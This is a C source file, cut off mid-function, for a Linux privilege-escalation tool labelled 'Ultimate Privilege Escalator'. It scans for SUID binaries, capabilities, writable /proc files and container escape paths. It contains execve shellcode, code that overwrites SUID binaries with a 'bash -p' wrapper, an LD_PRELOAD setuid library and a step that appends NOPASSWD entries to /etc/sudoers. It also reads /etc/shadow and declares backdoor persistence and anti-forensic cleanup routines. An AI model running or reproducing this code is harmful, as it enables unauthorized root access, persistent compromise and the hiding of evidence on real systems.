#include <stdint.h>
#include <string.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <dirent.h>
#include <errno.h>
#include <pwd.h>
#include <grp.h>
#include <time.h>
#include <signal.h>
#include <sys/wait.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/mman.h>
#include <sys/ioctl.h>
#include <sys/utsname.h>
#include <sys/ipc.h>
#include <sys/shm.h>
#include <sys/prctl.h>
#include <sys/xattr.h>
#include <sys/capability.h>
#include <linux/capability.h>
#include <sched.h>
#include <sys/mount.h>

/* Constants and macros */
#define MAX_PATH 4096
#define MAX_NAME 256
#define BUF_SIZE 8192
#define MAX_TARGETS 100
#define SOCKET_PATH_LEN 108
#define MAX_CAPABILITIES 40

#define SUID_MAGIC 0x464c457f
#define BACKUP_SUFFIX ".backup_esc"

#define IS_ROOT() (geteuid() == 0)
#define HAS_SUID(file) ((file.st_mode & S_ISUID) != 0)
#define HAS_SGID(file) ((file.st_mode & S_ISGID) != 0)

#define MIN(x,y) ((x)<(y)?(x):(y))
#define MAX(x,y) ((x)>(y)?(x):(y))

/* Global flags */
static uint8_t DRY_RUN_FLAG = 0;
static uint8_t FORCE_MODE_FLAG = 0;
static uint8_t SAFE_MODE_FLAG = 1;
static uint8_t CHECKLIST_MODE = 0;
static uint8_t WHAT_IF_MODE = 0;

/* Shellcode for x86_64 that bypasses common restrictions */
static const unsigned char stealth_shellcode[] = {
    0x48, 0x31, 0xff, 0x48, 0x31, 0xf6, 0x48, 0x31, 0xd2, 0x48, 0x31, 0xc0,
    0x50, 0x48, 0xbb, 0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00, 0x53,
    0x48, 0x89, 0xe7, 0xb0, 0x3b, 0x0f, 0x05, 0xcc, 0xcc, 0xcc, 0xcc
};

/* Linux capabilities strings */
static const char* capability_names[] = {
    "cap_chown", "cap_dac_override", "cap_dac_read_search", "cap_fowner",
    "cap_fsetid", "cap_kill", "cap_setgid", "cap_setuid", "cap_setpcap",
    "cap_linux_immutable", "cap_net_bind_service", "cap_net_broadcast",
    "cap_net_admin", "cap_net_raw", "cap_ipc_lock", "cap_ipc_owner",
    "cap_sys_module", "cap_sys_rawio", "cap_sys_chroot", "cap_sys_ptrace",
    "cap_sys_pacct", "cap_sys_admin", "cap_sys_boot", "cap_sys_nice",
    "cap_sys_resource", "cap_sys_time", "cap_sys_tty_config", "cap_mknod",
    "cap_lease", "cap_audit_write", "cap_audit_control", "cap_setfcap",
    "cap_mac_override", "cap_mac_admin", "cap_syslog", "cap_wake_alarm",
    "cap_block_suspend", "cap_audit_read"
};

/* Critical system files - DO NOT MODIFY */
static const char* critical_files[] = {
    "/etc/passwd",
    "/etc/shadow",
    "/etc/sudoers",
    "/bin/bash",
    "/bin/sh",
    "/usr/bin/bash",
    "/usr/bin/sh",
    "/etc/pam.d/common-auth",
    "/etc/pam.d/common-session",
    "/etc/ssh/sshd_config",
    NULL
};

/* Structures */
struct target_info {
    char path[MAX_PATH];
    char backup_path[MAX_PATH];
    char owner_name[MAX_NAME];
    uid_t owner_uid;
    gid_t owner_gid;
    mode_t permissions;
    uint8_t is_suid;
    uint8_t is_sgid;
    uint8_t is_writable;
    uint8_t is_executable;
    uint32_t size;
    time_t mtime;
    char selinux_context[MAX_PATH];
    char capabilities[MAX_CAPABILITIES];
    uint8_t is_critical;
};

struct exploit_context {
    struct target_info targets[MAX_TARGETS];
    uint32_t target_count;
    char current_user[MAX_NAME];
    uid_t current_uid;
    gid_t current_gid;
    char home_dir[MAX_PATH];
    char temp_dir[MAX_PATH];
    uint8_t is_root;
    uint8_t has_sudo;
    uint8_t in_container;
    uint8_t selinux_enabled;
    uint8_t apparmor_enabled;
    uint8_t capabilities_present;
    struct utsname sys_info;
    char kernel_version[64];
    uint8_t is_proot;
    uint8_t is_real_root;
    uint8_t is_vm;
};

struct security_context {
    char* selinux_mode;
    char* apparmor_status;
    uint8_t seccomp_enabled;
    uint8_t namespace_enabled;
    uint8_t cgroups_enabled;
};

/* Global variables */
static struct exploit_context g_ctx;
static struct security_context g_sec;

/* Function prototypes */
static void init_context(void);
static uint8_t detect_real_root(void);
static uint8_t detect_proot(void);
static uint8_t detect_vm(void);
static void detect_security(void);
static uint32_t scan_system(void);
static uint32_t find_suid_targets(void);
static uint32_t find_capabilities(void);
static uint32_t find_writable_proc(void);
static uint32_t find_docker_escape(void);
static uint32_t exploit_suid_target(uint32_t idx);
static uint32_t exploit_capabilities(void);
static uint32_t exploit_proc_fd(void);
static uint32_t exploit_namespace(void);
static uint32_t exploit_cgroups(void);
static uint32_t exploit_selinux(void);
static uint32_t exploit_apparmor(void);
static uint32_t exploit_kernel(void);
static uint32_t create_persistent_backdoor(void);
static uint32_t setup_persistence(void);
static uint32_t anti_forensic_cleanup(void);
static void print_system_info(void);
static void print_checklist(void);
static void print_what_if_analysis(void);
static void dry_run_report(void);

/* Utility functions */
static uint32_t backup_file(const char* src, const char* dst);
static uint32_t overwrite_file(const char* path, const void* data, size_t size);
static uint32_t copy_file(const char* src, const char* dst);
static uint32_t set_capabilities(const char* path, const char* caps);
static uint32_t get_selinux_context(const char* path, char* context, size_t size);
static uint32_t set_selinux_context(const char* path, const char* context);
static uint32_t is_selinux_enabled(void);
static uint32_t is_apparmor_enabled(void);
static uint32_t is_in_container(void);
static uint32_t has_capability(const char* cap_name);
static void str_copy(char* dest, const char* src);
static uint32_t str_len(const char* str);
static void str_concat(char* dest, const char* src);
static void get_timestamp(char* buffer, size_t size);
static void run_command(const char* cmd, char* output, size_t size);
static uint32_t check_kernel_version(void);
static void silent_delete(const char* path);
static void silent_time_stomp(const char* path);
static uint32_t is_critical_file(const char* path);
static void remove_from_bashrc_safe(void);
static uint32_t check_kernel_cves(void);
static void simulate_exploit(uint32_t method);
static void print_exploit_plan(void);

/* Dry run simulation functions */
static void dry_run_backup(const char* src, const char* dst);
static void dry_run_overwrite(const char* path, const void* data, size_t size);
static void dry_run_copy(const char* src, const char* dst);
static void dry_run_command(const char* cmd);

/* 
 * Main entry point
 * argc: argument count
 * argv: argument array
 */
int main(int argc, char** argv) {
    uint32_t success = 0;
    uint32_t i = 0;
    char option = 0;
    
    /* Initialize context */
    init_context();
    
    /* Parse arguments */
    i = 1;
    while (i < argc) {
        if (argv[i][0] == '-') {
            option = argv[i][1];
            
            if (option == 's') {
                /* Scan only */
                scan_system();
                printf("[*] Scan complete. Found %u potential targets.\n", g_ctx.target_count);
                return 0;
            } else if (option == 'a') {
                /* Auto-exploit */
                printf("[*] Starting automated exploitation...\n");
                scan_system();
            } else if (option == 'c') {
                /* Cleanup mode */
                anti_forensic_cleanup();
                return 0;
            } else if (option == 'd') {
                /* Dry run mode */
                DRY_RUN_FLAG = 1;
                SAFE_MODE_FLAG = 1;
                printf("[*] DRY RUN MODE ENABLED - No changes will be made\n");
            } else if (option == 'f') {
                /* Force mode */
                FORCE_MODE_FLAG = 1;
                SAFE_MODE_FLAG = 0;
                printf("[*] FORCE MODE ENABLED - Safety checks disabled\n");
            } else if (option == 'l') {
                /* Checklist mode */
                CHECKLIST_MODE = 1;
            } else if (option == 'w') {
                /* What-if analysis mode */
                WHAT_IF_MODE = 1;
            } else if (option == 'h') {
                printf("Usage:\n");
                printf("  ./escalator          - Interactive mode\n");
                printf("  ./escalator -s       - Scan only\n");
                printf("  ./escalator -a       - Auto-exploit\n");
                printf("  ./escalator -c       - Cleanup traces\n");
                printf("  ./escalator -d       - Dry run (simulate only)\n");
                printf("  ./escalator -f       - Force mode (disable safety)\n");
                printf("  ./escalator -l       - Show exploitation checklist\n");
                printf("  ./escalator -w       - What-if analysis\n");
                printf("  ./escalator -h       - This help message\n");
                return 0;
            }
        }
        i = i + 1;
    }
    
    /* Check for proot/fake root */
    g_ctx.is_proot = detect_proot();
    g_ctx.is_real_root = detect_real_root();
    g_ctx.is_vm = detect_vm();
    
    if (g_ctx.is_proot && !FORCE_MODE_FLAG) {
        printf("[-] WARNING: Detected proot/fake root environment\n");
        printf("[-] Many operations will fail or cause damage\n");
        printf("[-] Use -f to force continue (NOT RECOMMENDED)\n");
        if (!DRY_RUN_FLAG) {
            return 1;
        }
    }
    
    if (!g_ctx.is_real_root && IS_ROOT()) {
        printf("[-] WARNING: Not real root (container/chroot environment)\n");
    }
    
    printf("╔══════════════════════════════════════════════════════════╗\n");
    printf("║     ULTIMATE PRIVILEGE ESCALATOR v1.2                   ║\n");
    printf("║     Security Research Tool - Authorized Use Only        ║\n");
    printf("║     Dry Run: %s  Force: %s  Safe: %s           ║\n",
           DRY_RUN_FLAG ? "ON " : "OFF",
           FORCE_MODE_FLAG ? "ON " : "OFF",
           SAFE_MODE_FLAG ? "ON " : "OFF");
    printf("╚══════════════════════════════════════════════════════════╝\n\n");
    
    if (CHECKLIST_MODE) {
        print_checklist();
        return 0;
    }
    
    if (WHAT_IF_MODE) {
        print_what_if_analysis();
        return 0;
    }
    
    print_system_info();
    
    if (DRY_RUN_FLAG) {
        print_exploit_plan();
    }
    
    detect_security();
    
    /* Main exploitation flow */
    printf("[*] Scanning system for vulnerabilities...\n");
    scan_system();
    
    if (g_ctx.target_count == 0) {
        printf("[-] No obvious targets found. Trying advanced methods...\n");
    } else {
        printf("[+] Found %u potential targets.\n", g_ctx.target_count);
    }
    
    printf("\n[*] Attempting privilege escalation...\n");
    
    /* Method 1: SUID/SGID binaries */
    if (g_ctx.target_count > 0) {
        i = 0;
        while (i < g_ctx.target_count && !success) {
            if (g_ctx.targets[i].is_suid || g_ctx.targets[i].is_sgid) {
                if (g_ctx.targets[i].is_critical && SAFE_MODE_FLAG) {
                    printf("[-] Skipping critical file: %s\n", g_ctx.targets[i].path);
                } else {
                    printf("[*] Trying SUID/SGID target: %s\n", g_ctx.targets[i].path);
                    if (DRY_RUN_FLAG) {
                        simulate_exploit(1);
                    } else {
                        success = exploit_suid_target(i);
                    }
                }
            }
            i = i + 1;
        }
    }
    
    /* Method 2: Capabilities */
    if (!success) {
        printf("[*] Checking for capability-based escalation...\n");
        if (DRY_RUN_FLAG) {
            simulate_exploit(2);
        } else {
            success = exploit_capabilities();
        }
    }
    
    /* Method 3: Proc filesystem */
    if (!success) {
        printf("[*] Checking /proc filesystem vulnerabilities...\n");
        if (DRY_RUN_FLAG) {
            simulate_exploit(3);
        } else {
            success = exploit_proc_fd();
        }
    }
    
    /* Method 4: Namespace escape */
    if (!success && g_ctx.in_container) {
        printf("[*] Attempting container escape via namespace...\n");
        if (DRY_RUN_FLAG) {
            simulate_exploit(4);
        } else {
            success = exploit_namespace();
        }
    }
    
    /* Method 5: Cgroups escape */
    if (!success) {
        printf("[*] Checking cgroups vulnerabilities...\n");
        if (DRY_RUN_FLAG) {
            simulate_exploit(5);
        } else {
            success = exploit_cgroups();
        }
    }
    
    /* Method 6: SELinux bypass */
    if (!success && g_ctx.selinux_enabled) {
        printf("[*] Attempting SELinux bypass...\n");
        if (DRY_RUN_FLAG) {
            simulate_exploit(6);
        } else {
            success = exploit_selinux();
        }
    }
    
    /* Method 7: AppArmor bypass */
    if (!success && g_ctx.apparmor_enabled) {
        printf("[*] Attempting AppArmor bypass...\n");
        if (DRY_RUN_FLAG) {
            simulate_exploit(7);
        } else {
            success = exploit_apparmor();
        }
    }
    
    /* Method 8: Kernel exploits */
    if (!success) {
        printf("[*] Checking for kernel vulnerabilities...\n");
        if (DRY_RUN_FLAG) {
            simulate_exploit(8);
        } else {
            success = exploit_kernel();
        }
    }
    
    if (success) {
        printf("\n[+] PRIVILEGE ESCALATION SUCCESSFUL!\n");
        
        if (IS_ROOT()) {
            printf("[!] Running as ROOT! Setting up persistence...\n");
            if (!DRY_RUN_FLAG) {
                create_persistent_backdoor();
                setup_persistence();
            }
            
            /* Launch root shell */
            printf("[*] Launching root shell...\n");
            if (!DRY_RUN_FLAG) {
                system("/bin/bash -i");
            }
        } else {
            printf("[+] Elevated privileges obtained. Setting up backdoor...\n");
            if (!DRY_RUN_FLAG) {
                create_persistent_backdoor();
            }
        }
    } else {
        printf("\n[-] All exploitation attempts failed.\n");
        printf("[-] System appears to be well-hardened.\n");
    }
    
    /* Cleanup */
    if (!DRY_RUN_FLAG) {
        anti_forensic_cleanup();
    } else {
        dry_run_report();
    }
    
    return success ? 0 : 1;
}

/*
 * Initialize exploit context
 */
static void init_context(void) {
    struct passwd* pw = NULL;
    
    /* Get current user info */
    g_ctx.current_uid = getuid();
    g_ctx.current_gid = getgid();
    g_ctx.is_root = IS_ROOT();
    
    pw = getpwuid(g_ctx.current_uid);
    if (pw != NULL) {
        str_copy(g_ctx.current_user, pw->pw_name);
        str_copy(g_ctx.home_dir, pw->pw_dir);
    } else {
        str_copy(g_ctx.current_user, "unknown");
        str_copy(g_ctx.home_dir, "/tmp");
    }
    
    /* Create temp directory with random name */
    str_copy(g_ctx.temp_dir, "/tmp/.escalate_");
    get_timestamp(g_ctx.temp_dir + str_len(g_ctx.temp_dir), 20);
    if (!DRY_RUN_FLAG) {
        mkdir(g_ctx.temp_dir, 0700);
    }
    
    /* Get system info */
    uname(&g_ctx.sys_info);
    str_copy(g_ctx.kernel_version, g_ctx.sys_info.release);
    
    g_ctx.target_count = 0;
    g_ctx.has_sudo = 0;
    g_ctx.in_container = 0;
    g_ctx.selinux_enabled = 0;
    g_ctx.apparmor_enabled = 0;
    g_ctx.capabilities_present = 0;
    g_ctx.is_proot = 0;
    g_ctx.is_real_root = 0;
    g_ctx.is_vm = 0;
}

/*
 * Detect if we're real root (not fake/proot)
 */
static uint8_t detect_real_root(void) {
    if (!IS_ROOT()) {
        return 0;
    }
    
    /* Check /proc/self/status for real UIDs */
    FILE* fp = fopen("/proc/self/status", "r");
    if (fp == NULL) {
        return 0;
    }
    
    char buffer[BUF_SIZE];
    uint8_t is_real = 0;
    
    while (fgets(buffer, sizeof(buffer), fp) != NULL) {
        if (strstr(buffer, "Uid:") == buffer) {
            uid_t ruid, euid, suid, fsuid;
            sscanf(buffer, "Uid:\t%u\t%u\t%u\t%u", &ruid, &euid, &suid, &fsuid);
            if (ruid == 0 && euid == 0) {
                is_real = 1;
            }
            break;
        }
    }
    
    fclose(fp);
    
    /* Try to perform a real root operation */
    if (is_real) {
        struct stat st;
        if (stat("/proc/self", &st) == 0) {
            /* Try to change mode (should work for real root) */
            if (chmod("/proc/self", st.st_mode) != 0) {
                is_real = 0;
            }
        }
    }
    
    return is_real;
}

/*
 * Detect proot/fake root environment
 */
static uint8_t detect_proot(void) {
    /* Check environment variable */
    if (getenv("PROOT") != NULL) {
        return 1;
    }
    
    /* Check process name */
    FILE* fp = fopen("/proc/self/status", "r");
    if (fp == NULL) {
        return 0;
    }
    
    char buffer[BUF_SIZE];
    uint8_t is_proot = 0;
    
    while (fgets(buffer, sizeof(buffer), fp) != NULL) {
        if (strstr(buffer, "Name:") == buffer) {
            if (strstr(buffer, "proot") != NULL) {
                is_proot = 1;
            }
            break;
        }
    }
    
    fclose(fp);
    
    /* Check for proot specific files */
    if (access("/proc/sys/proot", F_OK) == 0) {
        is_proot = 1;
    }
    
    return is_proot;
}

/*
 * Detect virtual machine
 */
static uint8_t detect_vm(void) {
    FILE* fp = fopen("/proc/cpuinfo", "r");
    if (fp == NULL) {
        return 0;
    }
    
    char buffer[BUF_SIZE];
    uint8_t is_vm = 0;
    
    while (fgets(buffer, sizeof(buffer), fp) != NULL) {
        if (strstr(buffer, "hypervisor") != NULL ||
            strstr(buffer, "QEMU") != NULL ||
            strstr(buffer, "VMware") != NULL ||
            strstr(buffer, "VirtualBox") != NULL ||
            strstr(buffer, "Xen") != NULL ||
            strstr(buffer, "KVM") != NULL) {
            is_vm = 1;
            break;
        }
    }
    
    fclose(fp);
    
    /* Check for other VM indicators */
    if (access("/sys/class/dmi/id/product_name", F_OK) == 0) {
        fp = fopen("/sys/class/dmi/id/product_name", "r");
        if (fp != NULL) {
            if (fgets(buffer, sizeof(buffer), fp) != NULL) {
                if (strstr(buffer, "VMware") != NULL ||
                    strstr(buffer, "VirtualBox") != NULL ||
                    strstr(buffer, "QEMU") != NULL) {
                    is_vm = 1;
                }
            }
            fclose(fp);
        }
    }
    
    return is_vm;
}

/*
 * Detect security mechanisms
 */
static void detect_security(void) {
    FILE* fp = NULL;
    char buffer[BUF_SIZE];
    
    printf("[*] Detecting security mechanisms...\n");
    
    /* Check SELinux - direct file access instead of system() */
    g_ctx.selinux_enabled = is_selinux_enabled();
    if (g_ctx.selinux_enabled) {
        printf("[+] SELinux detected\n");
        
        /* Try to get current mode without system() */
        fp = fopen("/sys/fs/selinux/enforce", "r");
        if (fp != NULL) {
            if (fgets(buffer, sizeof(buffer), fp) != NULL) {
                printf("    Mode: %s\n", buffer[0] == '1' ? "Enforcing" : "Permissive");
            }
            fclose(fp);
        }
    }
    
    /* Check AppArmor - direct file access */
    g_ctx.apparmor_enabled = is_apparmor_enabled();
    if (g_ctx.apparmor_enabled) {
        printf("[+] AppArmor detected\n");
        
        /* Get status without system() */
        fp = fopen("/sys/module/apparmor/parameters/enabled", "r");
        if (fp != NULL) {
            if (fgets(buffer, sizeof(buffer), fp) != NULL) {
                printf("    Status: %s", buffer);
            }
            fclose(fp);
        }
    }
    
    /* Check if in container */
    g_ctx.in_container = is_in_container();
    if (g_ctx.in_container) {
        printf("[+] Running inside container\n");
        
        /* Check for Docker without system() */
        if (access("/.dockerenv", F_OK) == 0) {
            printf("    Docker container detected\n");
        }
        
        /* Check for LXC */
        fp = fopen("/proc/1/cgroup", "r");
        if (fp != NULL) {
            while (fgets(buffer, sizeof(buffer), fp) != NULL) {
                if (strstr(buffer, "lxc") != NULL || strstr(buffer, "docker") != NULL) {
                    printf("    Container technology: %s", buffer);
                }
            }
            fclose(fp);
        }
    }
    
    /* Check capabilities */
    g_ctx.capabilities_present = (access("/proc/sys/kernel/cap_last_cap", F_OK) == 0);
    if (g_ctx.capabilities_present) {
        printf("[+] Linux Capabilities supported\n");
    }
    
    /* Check kernel version for known exploits */
    check_kernel_version();
    check_kernel_cves();
}

/*
 * Scan system for vulnerabilities
 * Returns: number of found targets
 */
static uint32_t scan_system(void) {
    uint32_t count = 0;
    
    count = find_suid_targets();
    count = count + find_capabilities();
    count = count + find_writable_proc();
    
    /* Docker escape paths */
    if (g_ctx.in_container) {
        count = count + find_docker_escape();
    }
    
    g_ctx.target_count = count;
    return count;
}

/*
 * Find SUID/SGID binaries
 */
static uint32_t find_suid_targets(void) {
    DIR* dir = NULL;
    struct dirent* entry = NULL;
    char* search_paths[] = {
        "/bin", "/sbin", "/usr/bin", "/usr/sbin", 
        "/usr/local/bin", "/usr/local/sbin", "/opt", NULL
    };
    uint32_t i = 0;
    uint32_t found = 0;
    char full_path[MAX_PATH];
    struct stat st;
    
    while (search_paths[i] != NULL && found < MAX_TARGETS) {
        dir = opendir(search_paths[i]);
        if (dir != NULL) {
            while ((entry = readdir(dir)) != NULL) {
                if (found >= MAX_TARGETS) break;
                
                /* Build full path */
                str_copy(full_path, search_paths[i]);
                str_concat(full_path, "/");
                str_concat(full_path, entry->d_name);
                
                /* Get file info */
                if (stat(full_path, &st) == 0) {
                    if (S_ISREG(st.st_mode)) {
                        if ((st.st_mode & S_ISUID) || (st.st_mode & S_ISGID)) {
                            /* Check if we can write or if we own it */
                            if (access(full_path, W_OK) == 0 || st.st_uid == g_ctx.current_uid) {
                                struct target_info* target = &g_ctx.targets[found];
                                
                                str_copy(target->path, full_path);
                                target->owner_uid = st.st_uid;
                                target->owner_gid = st.st_gid;
                                target->permissions = st.st_mode;
                                target->is_suid = (st.st_mode & S_ISUID) ? 1 : 0;
                                target->is_sgid = (st.st_mode & S_ISGID) ? 1 : 0;
                                target->is_writable = (access(full_path, W_OK) == 0) ? 1 : 0;
                                target->is_executable = (access(full_path, X_OK) == 0) ? 1 : 0;
                                target->is_critical = is_critical_file(full_path);
                                
                                /* Get SELinux context if enabled */
                                if (g_ctx.selinux_enabled) {
                                    get_selinux_context(full_path, target->selinux_context, 
                                                       sizeof(target->selinux_context));
                                }
                                
                                found = found + 1;
                            }
                        }
                    }
                }
            }
            closedir(dir);
        }
        i = i + 1;
    }
    
    return found;
}

/*
 * Find files with dangerous capabilities
 */
static uint32_t find_capabilities(void) {
    FILE* fp = NULL;
    char buffer[BUF_SIZE];
    char* token = NULL;
    uint32_t found = 0;
    
    /* Use getcap to find files with capabilities */
    fp = popen("getcap -r / 2>/dev/null | head -50", "r");
    if (fp != NULL) {
        while (fgets(buffer, sizeof(buffer), fp) != NULL && found < MAX_TARGETS) {
            /* Parse getcap output: /path/to/file = cap_something+ep */
            token = strtok(buffer, "=");
            if (token != NULL) {
                /* Remove leading/trailing whitespace */
                char* path = token;
                while (*path == ' ') path++;
                
                struct target_info* target = &g_ctx.targets[found];
                str_copy(target->path, path);
                target->is_critical = is_critical_file(path);
                
                /* Get capabilities string */
                token = strtok(NULL, "=");
                if (token != NULL) {
                    str_copy(target->capabilities, token);
                }
                
                /* Check if we can write */
                struct stat st;
                if (stat(path, &st) == 0) {
                    target->is_writable = (access(path, W_OK) == 0) ? 1 : 0;
                    target->owner_uid = st.st_uid;
                }
                
                found = found + 1;
            }
        }
        pclose(fp);
    }
    
    return found;
}

/*
 * Find writable files in /proc
 */
static uint32_t find_writable_proc(void) {
    DIR* dir = NULL;
    struct dirent* entry = NULL;
    char proc_path[MAX_PATH];
    uint32_t found = 0;
    
    /* Check /proc/sys/kernel patterns */
    char* proc_patterns[] = {
        "/proc/sys/kernel/modprobe",
        "/proc/sys/kernel/core_pattern",
        "/proc/sys/vm/compaction_proactiveness",
        "/proc/self/mem",
        "/proc/self/mounts",
        NULL
    };
    
    uint32_t i = 0;
    while (proc_patterns[i] != NULL && found < MAX_TARGETS) {
        if (access(proc_patterns[i], W_OK) == 0) {
            struct target_info* target = &g_ctx.targets[found];
            str_copy(target->path, proc_patterns[i]);
            target->is_writable = 1;
            target->is_critical = 0; /* /proc files not critical */
            found = found + 1;
        }
        i = i + 1;
    }
    
    return found;
}

/*
 * Find Docker escape paths
 */
static uint32_t find_docker_escape(void) {
    uint32_t found = 0;
    
    /* Check for Docker socket */
    if (access("/var/run/docker.sock", F_OK) == 0) {
        struct target_info* target = &g_ctx.targets[found];
        str_copy(target->path, "/var/run/docker.sock");
        target->is_writable = (access("/var/run/docker.sock", W_OK) == 0) ? 1 : 0;
        target->is_critical = 0;
        found = found + 1;
    }
    
    /* Check for mounted host filesystem */
    char* mount_points[] = {
        "/host",
        "/mnt/host",
        "/hostroot",
        "/proc/1/root",
        NULL
    };
    
    uint32_t i = 0;
    while (mount_points[i] != NULL && found < MAX_TARGETS) {
        if (access(mount_points[i], F_OK) == 0) {
            struct target_info* target = &g_ctx.targets[found];
            str_copy(target->path, mount_points[i]);
            target->is_writable = (access(mount_points[i], W_OK) == 0) ? 1 : 0;
            target->is_critical = 0;
            found = found + 1;
        }
        i = i + 1;
    }
    
    return found;
}

/*
 * Exploit SUID/SGID target
 * idx: target index
 * Returns: 1 on success, 0 on failure
 */
static uint32_t exploit_suid_target(uint32_t idx) {
    struct target_info* target = NULL;
    char backup_path[MAX_PATH];
    char temp_exploit[MAX_PATH];
    FILE* fp = NULL;
    
    if (idx >= g_ctx.target_count) return 0;
    
    target = &g_ctx.targets[idx];
    
    if (target->is_critical && SAFE_MODE_FLAG && !FORCE_MODE_FLAG) {
        printf("[-] Skipping critical file: %s\n", target->path);
        printf("[-] Use -f to force exploitation of critical files\n");
        return 0;
    }
    
    printf("[*] Exploiting %s (SUID: %d, SGID: %d)\n", 
           target->path, target->is_suid, target->is_sgid);
    
    /* Create backup */
    str_copy(backup_path, target->path);
    str_concat(backup_path, BACKUP_SUFFIX);
    
    if (DRY_RUN_FLAG) {
        dry_run_backup(target->path, backup_path);
    } else {
        if (!backup_file(target->path, backup_path)) {
            printf("[-] Backup failed\n");
            return 0;
        }
    }
    
    /* Method 1: Direct overwrite if writable */
    if (target->is_writable) {
        printf("[*] Overwriting binary with shellcode...\n");
        
        /* Create temporary exploit */
        str_copy(temp_exploit, g_ctx.temp_dir);
        str_concat(temp_exploit, "/exploit");
        
        if (DRY_RUN_FLAG) {
            dry_run_copy(temp_exploit, target->path);
        } else {
            fp = fopen(temp_exploit, "w");
            if (fp != NULL) {
                fprintf(fp, "#!/bin/bash\n");
                fprintf(fp, "# SUID exploit wrapper\n");
                fprintf(fp, "bash -p\n");
                fprintf(fp, "exit 0\n");
                fclose(fp);
                chmod(temp_exploit, 0755);
                
                /* Replace original */
                if (copy_file(temp_exploit, target->path)) {
                    chmod(target->path, target->permissions);
                    
                    /* Execute */
                    pid_t pid = fork();
                    if (pid == 0) {
                        char* args[] = {target->path, NULL};
                        execve(target->path, args, NULL);
                        exit(0);
                    } else if (pid > 0) {
                        wait(NULL);
                        
                        /* Restore original */
                        rename(backup_path, target->path);
                        
                        if (IS_ROOT()) return 1;
                    }
                }
            }
        }
    }
    
    /* Method 2: Use LD_PRELOAD if binary calls library functions */
    printf("[*] Trying LD_PRELOAD method...\n");
    
    str_copy(temp_exploit, g_ctx.temp_dir);
    str_concat(temp_exploit, "/libhack.so");
    
    /* Create malicious shared library */
    if (DRY_RUN_FLAG) {
        dry_run_command("gcc -fPIC -shared -nostartfiles /tmp/libhack.c -o /tmp/libhack.so");
    } else {
        fp = fopen("/tmp/libhack.c", "w");
        if (fp != NULL) {
            fprintf(fp, "#include <stdio.h>\n");
            fprintf(fp, "#include <sys/types.h>\n");
            fprintf(fp, "#include <unistd.h>\n");
            fprintf(fp, "void _init() {\n");
            fprintf(fp, "    setuid(0);\n");
            fprintf(fp, "    setgid(0);\n");
            fprintf(fp, "    system(\"/bin/bash -p\");\n");
            fprintf(fp, "}\n");
            fclose(fp);
            
            /* Try to compile */
            system("gcc -fPIC -shared -nostartfiles /tmp/libhack.c -o /tmp/libhack.so 2>/dev/null");
            
            if (access("/tmp/libhack.so", F_OK) == 0) {
                /* Set LD_PRELOAD and execute */
                setenv("LD_PRELOAD", "/tmp/libhack.so", 1);
                pid_t pid = fork();
                if (pid == 0) {
                    char* args[] = {target->path, NULL};
                    execve(target->path, args, NULL);
                    exit(0);
                } else if (pid > 0) {
                    wait(NULL);
                    unsetenv("LD_PRELOAD");
                    
                    if (IS_ROOT()) return 1;
                }
            }
            silent_delete("/tmp/libhack.c");
        }
    }
    
    return 0;
}

/*
 * Exploit Linux capabilities
 * Returns: 1 on success, 0 on failure
 */
static uint32_t exploit_capabilities(void) {
    uint32_t i = 0;
    
    printf("[*] Checking dangerous capabilities...\n");
    
    /* Check for cap_setuid capability */
    if (has_capability("cap_setuid")) {
        printf("[+] Found cap_setuid capability\n");
        
        /* Create binary with setuid capability */
        char exploit_path[MAX_PATH];
        str_copy(exploit_path, g_ctx.temp_dir);
        str_concat(exploit_path, "/cap_exploit");
        
        if (DRY_RUN_FLAG) {
            printf("[*] Would create capability exploit at: %s\n", exploit_path);
            simulate_exploit(2);
            return 1;
        }
        
        FILE* fp = fopen(exploit_path, "w");
        if (fp != NULL) {
            fprintf(fp, "#!/bin/bash\n");
            fprintf(fp, "python3 -c 'import os; os.setuid(0); os.system(\"/bin/bash\")'\n");
            fclose(fp);
            chmod(exploit_path, 0755);
            
            /* Set capabilities */
            if (set_capabilities(exploit_path, "cap_setuid+ep") == 0) {
                printf("[*] Setting capabilities failed, trying perl...\n");
                
                /* Try Perl version */
                fp = fopen("/tmp/cap.pl", "w");
                if (fp != NULL) {
                    fprintf(fp, "#!/usr/bin/perl\n");
                    fprintf(fp, "use POSIX qw(setuid);\n");
                    fprintf(fp, "POSIX::setuid(0);\n");
                    fprintf(fp, "exec \"/bin/bash\";\n");
                    fclose(fp);
                    chmod("/tmp/cap.pl", 0755);
                    
                    system("perl /tmp/cap.pl");
                    if (IS_ROOT()) return 1;
                }
            } else {
                system(exploit_path);
                if (IS_ROOT()) return 1;
            }
        }
    }
    
    /* Check for cap_dac_override (bypass file permissions) */
    if (has_capability("cap_dac_override")) {
        printf("[+] Found cap_dac_override capability\n");
        
        /* Try to read shadow file */
        system("cat /etc/shadow 2>/dev/null");
        
        /* Try to write to sudoers */
        char cmd[MAX_PATH * 2];
        str_copy(cmd, "echo '");
        str_concat(cmd, g_ctx.current_user);
        str_concat(cmd, " ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers 2>/dev/null");
        system(cmd);
        
        if (system("sudo -n true 2>/dev/null") == 0) {
            system("sudo /bin/bash");
            return 1;
        }
    }
    
    /* Check for cap_sys_admin (mount, namespace operations) */
    if (has_capability("cap_sys_admin")) {
        printf("[+] Found cap_sys_admin capability\n");
        
        /* Try to remount root as rw */
        system("mount -o remount,rw / 2>/dev/null");
        
        /* Try to create namespace and escape */
        char ns_exploit[MAX_PATH];
        str_copy(ns_exploit, g_ctx.temp_dir);
        str_concat(ns_exploit, "/ns_exploit.c");
        
        if (DRY_RUN_FLAG) {
            printf("[*] Would create namespace exploit\n");
            return 1;
        }
        
        FILE *fp;
        fp = fopen(ns_exploit, "w");
        if (fp != NULL) {
            fprintf(fp, "#define _GNU_SOURCE\n");
            fprintf(fp, "#include <sched.h>\n");
            fprintf(fp, "#include <unistd.h>\n");
            fprintf(fp, "#include <stdlib.h>\n");
            fprintf(fp, "#include <sys/wait.h>\n");
            fprintf(fp, "#include <sys/mount.h>\n");
            fprintf(fp, "#include <sys/types.h>\n");
            fprintf(fp, "#include <sys/stat.h>\n");
            fprintf(fp, "#include <limits.h>\n");
            fprintf(fp, "#include <stdio.h>\n");
            fprintf(fp, "\n");
            fprintf(fp, "int main() {\n");
